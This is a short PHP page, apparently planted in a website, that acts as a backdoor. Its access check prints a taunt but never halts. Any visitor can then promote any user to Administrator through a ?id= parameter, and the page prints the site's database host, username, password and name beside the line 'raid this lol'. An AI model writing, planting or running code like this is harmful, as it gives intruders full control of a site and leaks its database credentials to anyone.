<?php
require_once($_SERVER['DOCUMENT_ROOT'] . "/maincore/config.php");
if (!isset($_USER) || ($_USER['user_admin'] !== 'Administrator' && $_USER['user_admin'] !== 'Moderator')) {
    print("woaaaaaaaaaaaaaaaaaaaaa");
}
if (isset($_GET['id']) && is_numeric($_GET['id'])) {
    $stmt = $conn->prepare("SELECT username FROM users WHERE id = ?");
    $stmt->execute([$_GET['id']]);
    $user = $stmt->fetch(PDO::FETCH_ASSOC);
    if ($user) {
        $stmt = $conn->prepare("UPDATE users SET user_admin = ? WHERE id = ?");
        $stmt->execute(['Administrator', $_GET['id']]);
        echo "<p>hey<b>" . htmlspecialchars($user['username']) ."</b>is now <b>a fucking admin</b>.</p>";
    } else { echo "use ?id=(id) to give admin to a user lollll"; }
}
?>
<h1>use ?id=(id) to give admin to a user lollll</h1>
<h1>you got free admin</h1>
raid this lol | <?=$host?> - <?=$username?> - <?=$password?> - <?=$dbname?> 
